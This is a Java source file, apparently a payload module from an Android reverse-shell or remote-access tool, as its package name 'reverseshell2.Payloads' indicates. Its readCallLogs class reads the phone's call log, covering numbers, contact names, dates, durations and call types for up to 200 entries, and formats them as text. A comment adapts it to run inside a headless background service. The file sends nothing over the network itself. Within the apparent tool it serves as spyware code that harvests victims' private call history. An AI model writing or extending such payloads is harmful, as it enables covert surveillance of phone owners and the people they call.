package com.example.reverseshell2.Payloads;

import android.app.Activity;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.provider.CallLog;

import java.util.Date;

public class readCallLogs {

    Context context;
    Activity activity;

    public readCallLogs(Context context, Activity activity) {
        this.context = context;
        this.activity = activity;
    }

    /**
     * [FIX] lecture via ContentResolver (plus de Activity.managedQuery qui faisait
     * un NPE en mode service headless). Retourne un message clair en cas de
     * permission refusee ou de journal vide.
     */
    public String readLogs() {
        Uri allCalls = Uri.parse("content://call_log/calls");
        Cursor c = null;
        try {
            c = context.getContentResolver().query(allCalls, null, null, null, null);
            if (c == null) {
                return "Journal d'appels inaccessible (permission READ_CALL_LOG ?).\n";
            }
            if (!c.moveToFirst()) {
                return "Aucun appel dans le journal.\n";
            }
            StringBuilder out = new StringBuilder();
            int idx = 0;
            do {
                String num = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                String name = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME));
                String duration = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                int type = c.getInt(c.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                long callDate = c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DATE));
                Date callDayTime = new Date(callDate);
                String typeLabel;
                switch (type) {
                    case CallLog.Calls.INCOMING_TYPE:
                        typeLabel = "Entrant";
                        break;
                    case CallLog.Calls.OUTGOING_TYPE:
                        typeLabel = "Sortant";
                        break;
                    case CallLog.Calls.MISSED_TYPE:
                        typeLabel = "Manque";
                        break;
                    default:
                        typeLabel = String.valueOf(type);
                        break;
                }
                out.append("#").append(idx).append("\n")
                        .append("Number : ").append(num == null ? "inconnu" : num).append("\n")
                        .append("Name : ").append(name == null ? "inconnu" : name).append("\n")
                        .append("Date : ").append(callDayTime).append("\n")
                        .append("Duration : ").append(duration).append(" s\n")
                        .append("Type : ").append(typeLabel).append("\n\n");
                idx++;
            } while (c.moveToNext() && idx < 200);
            return out.toString();
        } catch (SecurityException se) {
            return "Permission READ_CALL_LOG refusee.\n";
        } catch (Exception e) {
            return "Erreur lecture journal d'appels : " + e.getMessage() + "\n";
        } finally {
            if (c != null) {
                try {
                    c.close();
                } catch (Exception ignored) {
                }
            }
        }
    }
}
